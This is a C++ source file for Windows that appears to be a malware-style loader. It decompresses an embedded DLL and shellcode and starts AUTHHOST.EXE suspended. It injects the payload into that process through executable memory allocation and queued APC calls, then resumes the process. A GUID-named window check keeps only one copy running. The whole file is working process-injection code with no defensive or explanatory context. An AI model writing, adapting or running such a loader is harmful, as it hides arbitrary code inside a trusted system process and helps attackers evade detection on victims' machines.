#include "stdafx.h"

extern const UCHAR SC_begin[], SC_end[];
extern const UCHAR DLL_begin[], DLL_end[];

_NT_BEGIN

HRESULT Unzip2(
	_In_ LPCVOID CompressedData1,
	_In_ ULONG CompressedDataSize1,
	_In_ LPCVOID CompressedData2,
	_In_ ULONG CompressedDataSize2,
	_Out_ PVOID* pUncompressedBuffer1,
	_Out_ ULONG* pUncompressedDataSize1,
	_Out_ PVOID* pUncompressedBuffer2,
	_Out_ ULONG* pUncompressedDataSize2);

NTSTATUS InjectSc(
	_In_ HANDLE hProcess,
	_In_ HANDLE hThread,
	_In_ PVOID pv,
	_In_ SIZE_T cb,
	_In_ ULONG EntryPoint,
	_In_ PVOID Param)
{
	NTSTATUS status;

	SIZE_T RegionSize = cb;
	PVOID BaseAddress = 0;

	if (0 <= (status = NtAllocateVirtualMemory(hProcess, &BaseAddress, 0, &RegionSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE)))
	{
		if (0 <= (status = ZwWriteVirtualMemory(hProcess, BaseAddress, pv, cb, &cb)))
		{
			if (0 <= (status = ZwQueueApcThread(hThread,
				(PKNORMAL_ROUTINE)RtlOffsetToPointer(BaseAddress, EntryPoint),
				BaseAddress, (PVOID)(ULONG_PTR)EntryPoint, Param)))
			{
				ZwQueueApcThread(hThread, (PKNORMAL_ROUTINE)VirtualFree, BaseAddress, 0, (PVOID)(ULONG_PTR)MEM_RELEASE);
				BaseAddress = 0;
			}
		}

		if (BaseAddress) NtFreeVirtualMemory(hProcess, &BaseAddress, &RegionSize, MEM_RELEASE);
	}

	return status;
}

NTSTATUS NTAPI InjectDLL(_In_ HANDLE hProcess, _In_ HANDLE hThread)
{
	PVOID pvSC, pvDLL;
	ULONG cbSC, cbDLL;
	NTSTATUS status = 0;
	if (!(status = Unzip2(
		DLL_begin, (ULONG)(DLL_end - DLL_begin),
		SC_begin, (ULONG)(SC_end - SC_begin),
		&pvDLL, &cbDLL, &pvSC, &cbSC)))
	{
		status = InjectSc(hProcess, hThread, pvDLL, cbDLL + cbSC, cbDLL, 0);
		LocalFree(pvDLL);
	}

	return status;
}

void WINAPI ep(void*)
{
	if (!FindWindow(L"Local\\{0E3F78CA-74284EB4-820CC98A29139782}", 0))
	{
		WCHAR explorer[MAX_PATH];
		if (SearchPathW(0, L"AUTHHOST.EXE", 0, _countof(explorer), explorer, 0))
		{
			PROCESS_INFORMATION pi;
			STARTUPINFOW si = { sizeof(si) };

			if (CreateProcessW(explorer, const_cast<PWSTR>(L"\n0\r"), 0, 0, 0, CREATE_SUSPENDED, 0, 0, &si, &pi))
			{
				if (0 > InjectDLL(pi.hProcess, pi.hThread))
				{
					TerminateProcess(pi.hProcess, 0);
				}

				ResumeThread(pi.hThread);
				NtClose(pi.hThread);
				NtClose(pi.hProcess);
			}
		}
	}

	ExitProcess(0);
}

_NT_END